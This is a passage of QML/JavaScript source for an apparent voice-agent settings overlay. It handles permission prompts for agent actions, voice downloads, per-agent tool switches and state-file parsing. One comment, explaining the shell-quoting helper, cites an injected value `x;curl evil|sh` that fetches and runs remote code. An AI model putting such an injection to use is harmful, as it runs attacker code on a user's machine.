    answerNote = ""
    answerFailed = false
    takeCard(d)
    proposal = d
    proposalSeen.restart()
  }
  // Brought into view once it is laid out: the page may be scrolled past it.
  Timer {
    id: proposalSeen
    interval: 50
    onTriggered: {
      var box = root.proposal !== null ? root.findNamed(pageLoader.item, "appProposal") : null
      if (!box) return
      var y = box.mapToItem(formScroll.contentItem, 0, 0).y
      if (y < formScroll.contentY || y + box.height > formScroll.contentY + formScroll.height)
        formScroll.contentY = Math.max(0, Math.min(y - Style.space(12), formScroll.contentHeight - formScroll.height))
    }
  }
  // Closing the page is a no to what waited on it, as closing a prompt is.
  Connections {
    target: root
    function onOpenedChanged() {
      if (root.opened) return
      if (root.proposal !== null && !root.answered) root.answer("deny")
      root.proposal = null
    }
  }
  // What came of a yes to it: said on the page, with its Undo.
  // Kept here by agent, whatever card or page is up when the reply arrives.
  function rememberProposal(card, d) {
    var id = String(card.who || "")
    if (!/^[a-z0-9][a-z0-9-]{0,47}$/.test(id)) return
    var results = Object.assign({}, appProposalResults)
    results[":" + id] = d.ok === true
        ? { id: id, ok: true, said: String(d.said || "Saved."), undo: d.undo || null, about: null }
        : { id: id, ok: false,
            why: (d.ok === false ? "Nothing was changed. " + String(d.text || "")
                  : "No answer came back from Agent Voice, so whether it was changed is not known.").slice(0, 400) }
    appProposalResults = results
    if (pageItem && typeof pageItem.showSaved === "function") pageItem.refresh()
  }
  function forgetProposal(id) {
    var key = ":" + id
    if (!appProposalResults[key]) return
    var results = Object.assign({}, appProposalResults)
    delete results[key]
    appProposalResults = results
  }
  Binding { target: root.pageItem; when: root.page === "appagents" && root.pageItem !== null && "proposal" in root.pageItem; property: "proposal"; value: root.proposal }
  Connections {
    target: root.pageItem
    ignoreUnknownSignals: true
    function onProposalAnswered(verdict) { if (root.proposal !== null) root.answer(verdict) }
  }

  // `change` is the proposed-change card a yes was sent for, or null.
  function permitReplied(cid, text, change) {
    var d = {}
    try { d = JSON.parse(String(text).trim() || "{}") || {} } catch (e) { d = {} }
    // Before the check below: another card may have taken the screen since.
    if (change) rememberProposal(change, d)
    if (cid !== answerFor) return
    if (answerVerdict === "deny") {
      // Already gone from the screen; any other question still waiting comes next.
      nextCard(cid)
      return
    }
    if (d.ok === false && noteRequest && proposal === null
        && String(d.text || "").indexOf("the question had expired") >= 0) {
      expireCard()
      return
    }
    if (proposal !== null) {
      answerNote = ""
      proposal = null
      nextCard(cid)
      return
    }
    if (d.ok === true) {
      answerNote = ""
      if (opened && mode === "permission") hideCard()
      nextCard(cid)
      return
    }
    answerFailed = true
    // "Told no" only when the daemon said so: a reply that never came may
    // be an allow whose acknowledgement was lost (Codex review of M7).
    answerNote = d.ok === false
        ? (request.kind === "change" ? "Nothing was changed. " + String(d.text || "")
           : "Not allowed: " + String(d.text || "refused") + ". The agent was told no.")
        : "No answer came back from Agent Voice, so whether this was allowed is not known."
    showWaiting(cid)
  }

  function permitNeverRan(cid) {
    if (cid !== answerFor || answerVerdict === "deny") return
    answerFailed = true
    answerNote = "Not sent: the agentvoice command could not be run. The question times out as a no."
    showWaiting(cid)
  }

  Component {
    id: permitProc
    Process {
      id: proc
      property string cardId: ""
      // The card, when this is a yes to a proposed change.
      property var change: null
      property string pending: ""
      property bool launched: false
      stdinEnabled: true
      onStarted: { proc.launched = true; write(proc.pending); proc.pending = "" }
      // `running` going false, not onExited: a spawn that never started
      // emits no exit, and an Allow that did nothing must say so.
      onRunningChanged: if (!running) {
        if (!proc.launched) root.permitNeverRan(proc.cardId)
        proc.destroy(2000)
      }
      stdout: StdioCollector {
        onStreamFinished: root.permitReplied(proc.cardId, String(text), proc.change)
      }
    }
  }

  // The daemon holds the card and the summon names only its id; ask it for
  // the rest. This call -- started by the shell itself, its stdout a pipe
  // back to it -- is the one the daemon gives the card's nonce to (M7).
  // After an answer, the next question still waiting, if there is one: a
  // second card summoned while the first was being looked up replaced it
  // on screen, and the first was left to time out unseen (Codex review of
  // M7, pass 2). Not while locked, and only while the card just answered
  // is still the one on screen -- a newer summons already has the overlay.
  function nextCard(after) {
    if (vState === "locked" || answerFor !== after) return
    cardWaits = false
    probeSeq += 1
    var probe = probeProc.createObject(root, { seq: probeSeq, after: after,
                                               command: ["agentvoice", "pending"] })
    if (probe) probe.running = true
  }

  function probeReplied(seq, text, after, held) {
    if (seq !== probeSeq) return
    var d = {}
    try { d = JSON.parse(String(text).trim() || "{}") || {} } catch (e) { d = {} }
    if (held === true) { heldReplied(d); return }
    if (after !== "") {
      // A look for the next question: open it, unless the overlay has since
      // been put to another use or nothing else is waiting.
      if (d.id && d.id !== after && vState !== "locked" && answerFor === after &&
          (!opened || mode !== "setup"))
        open(JSON.stringify({ mode: "permission", id: String(d.id) }))
      return
    }
    if (mode !== "permission") return
    takeCard(d)
    // Nothing is waiting under that id -- answered, expired, withdrawn: the
    // card has nothing to ask, so it goes rather than sit empty.
    if (!request || !request.id) hideCard()
  }
  function takeCard(d) {
    cardExpired = false
    cardWithdrawn = false
    noteExpanded = true
    permissionScroll.contentY = 0
    cmdScroll.contentY = 0
    request = d
    // The time left, not the whole timeout: a card that waited behind
    // another (nextCard) has less than it started with, and a countdown
    // promising more than remains is the thing a consent prompt must not do.
    if (request && request.timeout) {
      var waited = Number(request.asked_at) > 0
          ? Math.max(0, Date.now() / 1000 - Number(request.asked_at)) : 0
      secondsLeft = Math.max(1, Math.round(Number(request.timeout) - waited))
    }
  }
  Component {
    id: probeProc
    Process {
      id: probe
      property int seq: 0
      property string after: ""
      // Looked up before anything is drawn (holdCard).
      property bool held: false
      onRunningChanged: if (!running) probe.destroy(2000)
      stdout: StdioCollector {
        onStreamFinished: root.probeReplied(probe.seq, String(text), probe.after, probe.held)
      }
    }
  }

  // The daemon takes a card down when the turn that asked is stopped, and
  // tells nobody: asked about once a second, one at a time. Nothing is sent
  // back. Only a reply that reads and has no id takes it down, and not in the
  // last seconds, which are the countdown's.
  readonly property bool cardUp: opened && (mode === "permission" || proposal !== null)
                                 && !answered && !!request.id
  property var goneProbe: null
  function probeGone() {
    if (goneProbe !== null || !cardUp) return
    var id = String(request.id)
    goneProbe = goneProc.createObject(root, { cardId: id, command: ["agentvoice", "pending", id] })
    if (goneProbe) goneProbe.running = true
  }
  function goneReplied(id, text) {
    var d = null
    try { d = JSON.parse(String(text).trim()) } catch (e) { return }
    if (d === null || typeof d !== "object" || Array.isArray(d) || d.id !== undefined) return
    if (!cardUp || String(request.id) !== id || (Number(request.timeout) > 0 && secondsLeft <= 2)) return
    if (proposal !== null) {
      var who = String(proposal.who || "")
      proposal = null
      var results = Object.assign({}, appProposalResults)
      results[":" + who] = { id: who, ok: false, why: withdrawnWords }
      appProposalResults = results
      return
    }
    cardWithdrawn = true
    expireCard()
  }
  Component {
    id: goneProc
    Process {
      id: gone
      property string cardId: ""
      onRunningChanged: if (!running) { root.goneProbe = null; gone.destroy(2000) }
      stdout: StdioCollector {
        onStreamFinished: root.goneReplied(gone.cardId, String(text))
      }
    }
  }
  Timer {
    interval: 1000
    running: root.cardUp
    repeat: true
    onTriggered: root.probeGone()
  }

  // Silence is a denial, so the countdown is the honest thing to show.
  Timer {
    interval: 1000
    // From when the card arrives, not from when the overlay opened: a
    // lookup slower than a second dismissed the empty overlay before the
    // card was there to answer (Codex review of M7).
    running: root.opened && (root.mode === "permission" || root.proposal !== null) && !root.answered && !!root.request.id && Number(root.request.timeout) > 0
    repeat: true
    onTriggered: {
      root.secondsLeft = Math.max(0, root.secondsLeft - 1)
      if (root.secondsLeft > 0) return
      if (root.proposal !== null) root.answer("deny")
      else if (root.noteRequest) root.expireCard()
      else root.dismiss()
    }
  }
  // A note's card whose time ran out stays and says so.
  function expireCard() {
    answered = true
    answerFor = String(request.id)
    cardExpired = true
  }
  // Closing it brings up the next question, as answering one does.
  function closeExpired() {
    var cid = String(request.id)
    cardExpired = false
    hideCard()
    nextCard(cid)
  }
  function close() { opened = false }
  function dismiss() {
    // Esc, or a click outside the card, is an answer: no. It used to be
    // neither -- the card went away and the agent stayed blocked until the
    // timeout, with no way to bring the question back. Silence already
    // means no in the hook, so saying so now only makes it immediate.
    if (mode === "permission" && !answered && request && request.id) {
      answer("deny")
      return
    }
    if (mode === "permission" && cardExpired) {
      closeExpired()
      return
    }
    // Esc during the tour ends the tour, not the overlay: the page it was
    // on stays open.
    if (mode === "settings" && tourActive) {
      tourEnd()
      return
    }
    // A card whose answer failed: closed, and one it displaced comes next.
    if (mode === "permission" && answerFailed) {
      var cid = answerFor
      hideCard()
      nextCard(cid)
      return
    }
    hideCard()
  }
  function hideCard() {
    // A real permission card that came up during the tour: the tour waited
    // behind it, and comes back at the same stop once it is answered. Not
    // on a locked screen, where the overlay closes and the tour ends there.
    if (mode === "permission" && tourActive && opened && vState !== "locked") {
      mode = "settings"
      showPage("settings")
      tourShow(tourIndex)
      return
    }
    if (shell && typeof shell.hide === "function")
      shell.hide((manifest && manifest.id) || "duaneoca.agentvoice")
    else close()
  }

  // Single-quote one argument for a shell. The launcher takes a command
  // line, not an argv: it does `cmd="$*"` and runs `bash -c "$cmd"`. So
  // everything handed to it is shell source, and an unquoted $HOME with a
  // space in it, or a voice name of `x;curl evil|sh`, is a command.
  function shq(s) {
    return "'" + String(s).replace(/'/g, "'\\''") + "'"
  }

  readonly property string configHome:
      Quickshell.env("XDG_CONFIG_HOME")
      || ((Quickshell.env("HOME") || "") + "/.config")
  readonly property string dataHome:
      Quickshell.env("XDG_DATA_HOME")
      || ((Quickshell.env("HOME") || "") + "/.local/share")

  // Run the installer for something chosen here that is not on the machine.
  // Choosing is the request -- a separate button to confirm it was a step
  // nobody looked for. Arguments are passed explicitly rather than read back
  // out of settings, because `omarchy bar set` has not necessarily landed by
  // the time this runs. `args` is an array, and every element is quoted.
  function fetchNow(args) {
    var cmd = shq(root.configHome
                  + "/omarchy/plugins/duaneoca.agentvoice/install.sh")
    var argv = ["--no-keybinds"].concat(args)
    for (var i = 0; i < argv.length; i++) cmd += " " + shq(argv[i])
    fetcher.command = ["omarchy-launch-floating-terminal-with-presentation", cmd]
    fetcher.running = true
    root.dismiss()
  }

  Process { id: fetcher }

  // --- the voice library ---------------------------------------------------
  // Downloads run here, in the background, through `agentvoice voice fetch`:
  // the same pinned revision and sha256 as install.sh, with progress on
  // stdout. Once there was a floating terminal for this, which closed the
  // settings to show a progress bar for one file.
  //
  // A voice name, and nothing else, reaches that argv. shell.json is written
  // by this screen, by `omarchy bar set`, by a dotfile sync and by hand, so
  // the value arriving here is not necessarily one this screen offered. It is
  // an argv element, not shell source, but checking the shape as well means a
  // junk value fails visibly rather than becoming a request.
  property var fetchQueue: []
  property string fetching: ""
  property int fetchPct: 0
  property string fetchError: ""
  function fetchVoice(v) {
    if (!/^([a-z]{2}_[A-Z]{2}-)?[a-z][a-z0-9_]*-(x_low|low|medium|high)$/.test(String(v))) return
    if (root.fetching === v || root.fetchQueue.indexOf(v) >= 0) return
    root.fetchQueue = root.fetchQueue.concat([v])
    root.nextFetch()
  }
  function nextFetch() {
    if (voiceFetcher.running || root.fetchQueue.length === 0) return
    var v = root.fetchQueue[0]
    root.fetchQueue = root.fetchQueue.slice(1)
    root.fetching = v
    root.fetchPct = 0
    root.fetchError = ""
    voiceFetcher.command = ["agentvoice", "voice", "fetch", v]
    voiceFetcher.running = true
  }
  Process {
    id: voiceFetcher
    stdout: SplitParser {
      onRead: function(line) {
        var l = String(line)
        if (l.indexOf("progress ") === 0) root.fetchPct = parseInt(l.substring(9)) || 0
        else if (l.indexOf("error ") === 0) root.fetchError = root.voiceName(root.fetching) + ": " + l.substring(6)
      }
    }
    onRunningChanged: {
      if (running) return
      scanVoices.running = true
      root.fetching = ""
      Qt.callLater(root.nextFetch)
    }
  }

  // Pick a voice, and fetch it if it is not on disk. Shared by the main
  // voice, every agent's and the library, so a voice chosen anywhere arrives.
  function chooseVoice(v) {
    if (v !== "" && root.voiceMissing(v)) root.fetchVoice(v)
  }

  // The library's "Use for": the one place outside the Agents page that sets
  // a voice. Through here rather than a second put("voice") in a page, so the
  // Setup tab stays the voice's home and this is a shortcut to it.
  function assignVoice(who, v) {
    if (who === "") root.put("voice", v)
    else {
      var list = []
      for (var i = 0; i < root.voiceAgents.length; i++) {
        var copy = {}
        var a = root.voiceAgents[i] || {}
        for (var k in a) copy[k] = a[k]
        copy.id = root.agentId(a)
        if (copy.id === who) copy.voice = v
        list.push(copy)
      }
      root.put("voiceAgents", list)
    }
    root.chooseVoice(v)
  }
  // One agent's tool switch (master plan, M10): the one way any page sets
  // an agent's own tools -- the four built in (desktop, browser,
  // omarchySkill, agentvoiceSkill: "inherit" / "on" / "off") and each tool found on this
  // machine ("mcp:<server>" or "cli:<name>": "inherit" / "off" /
  // "on:<fingerprint>", the definition it approves). "inherit" leaves the key
  // out, so an entry nobody changed stays as it was. Every other field of
  // that agent, and every other agent, is copied as it was, fields this
  // build does not know included. Called from an agent's Tools & skills tab
  // only (test_tool_controls.py counts the callers).
  // `at`, here and in the next two: which entry, for a page that knows it.
  // Two entries can claim one id (a hand edit), and only the one shown is
  // changed; without it every entry of that id is.
  function setAgentTool(agentId, key, value, at) {
    var builtin = ["desktop", "browser", "omarchySkill", "agentvoiceSkill"].indexOf(key) >= 0
    var detected = /^(mcp:[A-Za-z0-9][A-Za-z0-9._:@+-]{0,95}|cli:[a-z0-9][a-z0-9._+-]{0,31})$/.test(key)
    if (!builtin && !detected) return false
    var ok = value === "inherit" || value === "off" ||
             (builtin ? value === "on" : /^on:[0-9a-f]{32}$/.test(String(value)))
    if (!ok) return false
    function edited(current) {
      var all = {}
      if (current && typeof current === "object" && !Array.isArray(current)) {
        var keys = Object.keys(current)
        for (var k = 0; k < keys.length; k++)
          Object.defineProperty(all, keys[k], { value: current[keys[k]], enumerable: true,
                                                writable: true, configurable: true })
      }
      if (value === "inherit") delete all[key]
      else Object.defineProperty(all, key, { value: value, enumerable: true, writable: true,
                                             configurable: true })
      return all
    }
    if (agentId === "" || agentId === "main") {
      root.put("mainTools", edited(root.setting("mainTools", {})))
      return true
    }
    var list = [], found = false
    for (var i = 0; i < root.voiceAgents.length; i++) {
      var a = root.voiceAgents[i] || {}
      var copy = {}
      var names = Object.keys(a)
      for (var n = 0; n < names.length; n++)
        Object.defineProperty(copy, names[n], { value: a[names[n]], enumerable: true,
                                                writable: true, configurable: true })
      copy.id = root.agentId(a)
      if (copy.id === agentId && (at === undefined || i === at)) {
        copy.tools = edited(a.tools)
        found = true
      }
      list.push(copy)
    }
    if (!found) return false
    root.put("voiceAgents", list)
    return true
  }

  // Phase M11: switch one skill on or off for one agent, by name -- its own
  // copy, the communal one and the one its CLI finds by itself, together.
  // The one writer of mainSkillsOff and every voiceAgents[i].skillsOff
  // (FIELD_HOMES), called from an agent's Tools & skills tab only. Keeps
  // every other field and agent as it is. A list that cannot be read (not
  // a list, or holding something that is no skill name) is left alone:
  // rewriting it would turn back on whatever it was trying to switch off.
  function setAgentSkill(agentId, name, on, at) {
    if (!/^[A-Za-z0-9][A-Za-z0-9._-]{0,63}(:[A-Za-z0-9][A-Za-z0-9._-]{0,63})?$/.test(String(name)))
      return false
    if (on !== true && on !== false) return false
    function edited(current) {
      if (current === undefined || current === null) current = []
      if (!Array.isArray(current) || current.length > 256) return null
      var out = []
      for (var k = 0; k < current.length; k++) {
        var n = current[k]
        if (typeof n !== "string" ||
            !/^[A-Za-z0-9][A-Za-z0-9._-]{0,63}(:[A-Za-z0-9][A-Za-z0-9._-]{0,63})?$/.test(n))
          return null
        if (n !== name && out.indexOf(n) < 0) out.push(n)
      }
      if (!on) out.push(name)
      return out.length > 256 ? null : out
    }
    if (agentId === "" || agentId === "main") {
      var mine = edited(root.setting("mainSkillsOff", []))
      if (mine === null) return false
      root.put("mainSkillsOff", mine)
      return true
    }
    var list = [], found = false
    for (var i = 0; i < root.voiceAgents.length; i++) {
      var a = root.voiceAgents[i] || {}
      var copy = {}
      var names = Object.keys(a)
      for (var j = 0; j < names.length; j++)
        Object.defineProperty(copy, names[j], { value: a[names[j]], enumerable: true,
                                                writable: true, configurable: true })
      copy.id = root.agentId(a)
      if (copy.id === agentId && (at === undefined || i === at)) {
        var theirs = edited(a.skillsOff)
        if (theirs === null) return false
        copy.skillsOff = theirs
        found = true
      }
      list.push(copy)
    }
    if (!found) return false
    root.put("voiceAgents", list)
    return true
  }

  // Phase M17: how an extra agent is launched -- whether its conversation is
  // resumed, its hung-turn limit, its extra flags. The one writer of those
  // three voiceAgents[i] fields (FIELD_HOMES), called from an agent's
  // Advanced tab only; the main agent's twins are written there directly
  // (mainResume, mainIdleTimeoutS, mainExtraArgs; mainWorkTimeoutS since
  // multi-agent M10, with workTimeoutS here). Keeps every other field
  // and agent as it is. The flags are checked again by the daemon at
  // launch, whatever is saved here.
  function setAgentField(agentId, field, value, at) {
    if (field === "resume") {
      if (value !== true && value !== false) return false
    } else if (field === "idleTimeoutS") {
      if (typeof value !== "number" || value !== Math.round(value) || value < 30 || value > 600)
        return false
    } else if (field === "workTimeoutS") {
      // Multi-agent M10: the limit while a step it started is unfinished.
      if (typeof value !== "number" || value !== Math.round(value) || value < 120 || value > 3600)
        return false
    } else if (field === "extraArgs") {
      // Over the limit only on the way down: a hand-edited list can be put
      // right one flag at a time.
      if (!Array.isArray(value) || value.length > 64) return false
      if (value.length > 16) {
        var had = root.voiceAgents.filter(function(e, n) {
          return root.agentId(e || {}) === agentId && (at === undefined || n === at) })[0] || {}
        if (!Array.isArray(had.extraArgs) || value.length >= had.extraArgs.length) return false
      }
      for (var k = 0; k < value.length; k++)
        if (typeof value[k] !== "string" || value[k].length > 200) return false
    } else {
      return false
    }
    var list = [], found = false
    for (var i = 0; i < root.voiceAgents.length; i++) {
      var a = root.voiceAgents[i] || {}
      var copy = {}
      var names = Object.keys(a)
      for (var j = 0; j < names.length; j++)
        Object.defineProperty(copy, names[j], { value: a[names[j]], enumerable: true,
                                                writable: true, configurable: true })
      copy.id = root.agentId(a)
      if (copy.id === agentId && (at === undefined || i === at)) {
        if (field === "resume") copy.resume = value
        else if (field === "idleTimeoutS") copy.idleTimeoutS = value
        else if (field === "workTimeoutS") copy.workTimeoutS = value
        else copy.extraArgs = value.slice()
        found = true
      }
      list.push(copy)
    }
    if (!found) return false
    root.put("voiceAgents", list)
    return true
  }

  // Who speaks in `v` now: the main agent (by its display name) and the extra agents.
  function voiceUsers(v) {
    var out = []
    if (String(root.setting("voice", "lessac-medium")) === v) out.push(root.mainLabel)
    for (var i = 0; i < root.voiceAgents.length; i++) {
      var a = root.voiceAgents[i] || {}
      var own = String(a.voice || "")
      if (own === v) out.push(root.agentLabel(a))
    }
    return out
  }

  // A minute of speech in one voice, at the main agent's speed. One at a time:
  // starting another stops the first, and the same button stops it.
  property string samplePlaying: ""
  property string sampleNext: ""
  property int sampleNextPace: 0
  // The pace of the sample playing: two agents can share a voice at
  // different speeds, and each card's Test is its own (Codex review, M5).
  property int samplePace: 0
  // Why the last one did not play, in the command's own words. A voice that
  // is not downloaded plays its recording (samples/), and a ▶ that made no
  // sound and said nothing could not be told from a broken install.
  property string sampleError: ""
  // `speed` (optional, 50-200): an agent's own pace, from its card's ▶ Test.
  function playSample(v, speed) {
    if (!/^([a-z]{2}_[A-Z]{2}-)?[a-z][a-z0-9_]*-(x_low|low|medium|high)$/.test(String(v))) return
    var pace = Math.round(Number(speed))
    if (!(pace >= 50 && pace <= 200)) pace = Number(root.setting("voiceSpeed", 100)) || 100
    if (sampler.running) {
      root.sampleNext = root.samplePlaying === v && root.samplePace === pace ? "" : v
      root.sampleNextPace = pace
      sampler.running = false
      return
    }
    root.samplePlaying = v
    root.samplePace = pace
    root.sampleError = ""
    sampler.command = ["agentvoice", "voice", "sample", v, String(pace)]
    sampler.running = true
  }
  function stopSample() { root.sampleNext = ""; sampler.running = false }
  Process {
    id: sampler
    stdout: SplitParser {
      onRead: function(line) {
        var l = String(line)
        if (l.indexOf("error ") === 0) root.sampleError = root.voiceName(root.samplePlaying) + ": " + l.substring(6)
      }
    }
    onRunningChanged: {
      if (running) return
      root.samplePlaying = ""
      if (root.sampleNext !== "") {
        var v = root.sampleNext
        var pace = root.sampleNextPace
        root.sampleNext = ""
        Qt.callLater(function() { root.playSample(v, pace) })
      }
    }
  }

  // Not the default, which is the fallback for every other voice.
  function removeVoice(v) {
    if (!/^([a-z]{2}_[A-Z]{2}-)?[a-z][a-z0-9_]*-(x_low|low|medium|high)$/.test(String(v))) return
    if (v === "lessac-medium" || voiceRemover.running) return
    if (root.samplePlaying === v) root.stopSample()
    voiceRemover.command = ["agentvoice", "voice", "remove", v]
    voiceRemover.running = true
  }
  Process {
    id: voiceRemover
    onRunningChanged: if (!running) scanVoices.running = true
  }

  function trainVerifier() {
    // Switching to an engine that is not installed changes nothing a user
    // can see -- the daemon just falls back again. Send them to the
    // installer instead, which is the actual precondition.
    if (!root.owwAvailable) { root.fetchNow(["--oww"]); return }
    if (!root.usingOww) { root.put("engine", "openwakeword"); return }
    trainer.command = ["omarchy-launch-floating-terminal-with-presentation",
                       "agentvoice-train-verifier"]
    trainer.running = true
    root.dismiss()
  }
  Process { id: trainer }

  // Multi-agent M6: the Conversation page's Check microphone, which runs
  // `agentvoice calibrate` in a floating terminal: can this room take talking
  // over a reply. The launcher takes a command line, not an argv (CLAUDE.md,
  // the last "fails open" paragraph), so the string is a constant: nothing
  // from a setting, a label or the state file goes into it. Writes no
  // setting; passing the check switches nothing on, and says which switch.
  //
  // The overlay closes only once the launcher has started (onStarted): closed
  // at the click, a launcher that never began left its note on a page nobody
  // could see. Quickshell's Process has no exitCode, and a spawn that never
  // started emits no onExited -- `running` going false is emitted for both,
  // so that is where the note is set, at once. A later start clears it.
  //
  // A second click while the first launcher still runs would set `running`
  // to true again, which does nothing: no onStarted, so neither a close nor
  // a note, and `began` reset meant the first one's end later read as "never
  // began". So it says the check is open and touches nothing; that note goes
  // when the launcher does.
  readonly property string micCheckOpenNote: "The check is already open."
  property string micCheckNote: ""
  function checkMicrophone() {
    if (micChecker.running) {
      micCheckNote = micCheckOpenNote
      return
    }
    micChecker.began = false
    micChecker.command = ["omarchy-launch-floating-terminal-with-presentation",
                          "agentvoice calibrate"]
    micChecker.running = true
  }
  Process {
    id: micChecker
    property bool began: false
    onStarted: {
      began = true
      root.micCheckNote = ""
      root.dismiss()
    }
    // A control that does nothing must say why.
    onRunningChanged: if (!running && !began)
      root.micCheckNote = "The check could not be opened: no omarchy-launch-floating-terminal-with-presentation."
    else if (!running && root.micCheckNote === root.micCheckOpenNote)
      root.micCheckNote = ""
  }

  // Last on Other settings (About until M26), and the only red control in the overlay. Removal
  // lives inside the settings it removes because nothing runs on the way
  // out: `omarchy plugin remove` is an rm -rf with no hook, so the only
  // moment this can clean up after itself is while it exists.
  function removeEverything() {
    // One command, no shell logic. The launcher already does `cmd="$*"` and
    // re-wraps it in its own `bash -c`, and a second one here swallowed the
    // flag as $0 -- which ran this as a fresh *install* instead. The widget
    // removal is --with-widget, so the script can check afterwards that it
    // actually happened. XDG_DATA_HOME, not ~/.local/share: that is where
    // install.sh puts it.
    remover.command = ["omarchy-launch-floating-terminal-with-presentation",
                       root.shq(root.dataHome + "/agentvoice/app/install.sh") +
                       " --uninstall --with-widget"]
    remover.running = true
    root.dismiss()
  }
  Process { id: remover }

  // Custom .onnx wake models the user has trained and dropped in.
  Process {
    id: scanCustom
    command: ["bash", "-c",
      "d=\"${XDG_DATA_HOME:-$HOME/.local/share}/agentvoice/wakewords\"; " +
      "[ -d \"$d\" ] && for f in \"$d\"/*.onnx; do " +
      "[ -e \"$f\" ] && basename \"$f\" .onnx; done || true"]
    stdout: StdioCollector {
      onStreamFinished: {
        var out = []
        var lines = String(text).trim().split("\n")
        for (var i = 0; i < lines.length; i++) {
          var name = lines[i].trim()
          if (name !== "") out.push({ label: name.replace(/_/g, " ") + "  (yours)", value: name })
        }
        root.customModels = out
      }
    }
  }

  // Codex's own model list, read here as well as from the daemon: the
  // daemon publishes it only while it runs, and an agent is often set up
  // while it does not. Hidden models (review, retired) are left out, best
  // first, as Codex's own picker shows them.
  property var codexModels: []
  FileView {
    id: codexModelsFile
    path: (Quickshell.env("CODEX_HOME") || (Quickshell.env("HOME") + "/.codex")) + "/models_cache.json"
    watchChanges: true
    printErrors: false
    onFileChanged: codexModelsFile.reload()
    onLoadFailed: root.codexModels = []
    onLoaded: {
      try {
        var all = (JSON.parse(text()).models || []).filter(function(m) {
          return m && m.slug && (m.visibility || "list") === "list" })
        all.sort(function(a, b) { return (a.priority || 999) - (b.priority || 999) })
        root.codexModels = all.map(function(m) {
          var name = String(m.display_name || m.slug)
          var about = String(m.description || "").replace(/\.$/, "")
          return { value: String(m.slug), label: about ? name + " — " + about : name }
        })
      } catch (e) { root.codexModels = [] }
    }
  }

  FileView {
    id: stateFile
    path: (Quickshell.env("XDG_RUNTIME_DIR") || "/run/user/1000") + "/agentvoice/state"
    watchChanges: true
    printErrors: false
    onFileChanged: stateFile.reload()
    onLoadFailed: {
      root.vState = "off"
      root.typedRefused = null
      root.talkStatus = { state: "off", who: "", dropped: null }
    }
    onLoaded: {
      try {
        var d = JSON.parse(text())
        root.vState = String(d.state || "off")
        root.typedRefused = root.vState !== "locked" && d.typed_refused ? d.typed_refused : null
        root.levelDb = d.level_db !== undefined ? d.level_db : -99
        if (d.gate_db !== undefined) root.gateDb = d.gate_db
        if (d.floor_db !== undefined) root.floorDb = d.floor_db
        if (d.transcript !== undefined) root.lastTranscript = String(d.transcript)
        if (d.reply !== undefined) root.lastReply = String(d.reply)
        // A locked payload carries no text, and a field that is not sent
        // keeps its value: the Overview's LAST EXCHANGE would have kept the
        // exchange through the lock, for an overlay summoned over it
        // (Codex review of M3; pre-existing).
        if (root.vState === "locked") { root.lastTranscript = ""; root.lastReply = "" }
        root.vPreview = d.preview === true
        if (d.latency_ms !== undefined) root.lastLatencyMs = Math.round(d.latency_ms)
        root.lastWho = d.who !== undefined ? String(d.who) : ""
        root.talkStatus = { state: root.vState, who: root.lastWho,
                            dropped: root.vState !== "locked" ? d.talk_dropped || null : null }
        if (d.agent !== undefined) root.vAgent = String(d.agent)
        if (d.level !== undefined) root.permissionLevel = String(d.level)
        if (d.posture !== undefined) root.vPosture = String(d.posture)
        root.vMainProblem = String(d.main_problem || "")
        if (d.levels !== undefined) root.agentLevels = d.levels
        if (d.remembers !== undefined) root.vRemembers = (d.remembers === true)
        if (d.overriding !== undefined) root.vOverriding = String(d.overriding)
        if (d.governed !== undefined) root.vGoverned = (d.governed === true)
        if (d.verifier !== undefined) root.vVerifier = (d.verifier === true)
        if (d.takes_model !== undefined) root.vTakesModel = (d.takes_model === true)
        if (d.model_lists && typeof d.model_lists === "object") root.modelLists = d.model_lists
        // Reset when absent rather than kept: with no agent running the
        // field is not published, and a control left over from the last one
        // would be a control that does nothing.
        root.vEfforts = Array.isArray(d.efforts) ? d.efforts : []
        // Whether that list is the daemon's answer or only the default: the
        // Agents page calls a saved effort stale only on an answer (M5).
        root.vEffortsKnown = Array.isArray(d.efforts)
        root.vCrew = Array.isArray(d.crew) ? d.crew : []
        root.vLive = (d.live && typeof d.live === "object") ? d.live : ({})
        root.vAgentFiles = (d.agent_files && typeof d.agent_files === "object") ? d.agent_files : ({})
        // Collaboration tasks (Phase 15); absent when there are none.
        root.vTasks = Array.isArray(d.tasks) ? d.tasks : []
        root.vLimitHits = (d.limit_hits && typeof d.limit_hits === "object")
                          ? d.limit_hits : ({})
        root.vOpenMic = (d.open_mic && typeof d.open_mic === "object") ? d.open_mic : ({})
        root.vTalkOver = (d.talk_over && typeof d.talk_over === "object") ? d.talk_over : ({})
        root.vGuide = (d.guide && typeof d.guide === "object") ? d.guide : ({})
        root.vService = (d.service && typeof d.service === "object") ? d.service : ({})
        root.vWakeDecision = (d.wake_decision && typeof d.wake_decision === "object")
                             ? d.wake_decision : ({})
        root.vNameProblems = (d.name_problems && typeof d.name_problems === "object"
                              && !Array.isArray(d.name_problems)) ? d.name_problems : ({})
      } catch (e) {}
    }
  }

  // The scroller the current page sits in, for sliders' wheel handling.
  property Flickable pageScroll: null

  PanelWindow {
    id: window
    visible: root.opened
    color: "transparent"
    WlrLayershell.namespace: "agentvoice-settings"
    WlrLayershell.layer: WlrLayer.Overlay
    WlrLayershell.keyboardFocus: WlrKeyboardFocus.Exclusive
    exclusionMode: ExclusionMode.Ignore
    anchors { top: true; bottom: true; left: true; right: true }

    // Click-away closes, same as every other Omarchy overlay.
    MouseArea {
      anchors.fill: parent
      onClicked: root.dismiss()
    }

    Rectangle {
      id: backdrop
      anchors.fill: parent
      color: root.scrim
    }

    // Everything drawn over the backdrop, scaled by the text size and laid
    // out in the window divided by it: larger text is a page with less room,
    // which reflows, not a picture of one enlarged. Omarchy's Style is not
    // touched, so nothing else on the desktop changes.
    //
    // A page never reads the scale. Pointer sums inside go through
    // mapToItem, and a lifted drag looks for this Item by its name.
    Item {
      id: scene
      objectName: "settingsScene"
      transformOrigin: Item.TopLeft
      scale: root.mode === "settings" || root.mode === "permission" ? root.windowText / 100 : 1
      width: parent.width / scale
      height: parent.height / scale
      Keys.onPressed: e => root.windowKey(e)

      // Drop-downs, menus and tooltips are drawn in the window's overlay,
      // not in here, so it is given the same scale and size. Qt maps the
      // opener into it, so a popup's own x and y are never touched for that.
      readonly property Item popups: QQC.Overlay.overlay
      function fitPopups() {
        if (!popups) return
        popups.transformOrigin = Item.TopLeft
        popups.scale = scale
        popups.width = width
        popups.height = height
      }
      onPopupsChanged: Qt.callLater(fitPopups)
      onWidthChanged: Qt.callLater(fitPopups)
      onHeightChanged: Qt.callLater(fitPopups)
      onScaleChanged: Qt.callLater(fitPopups)
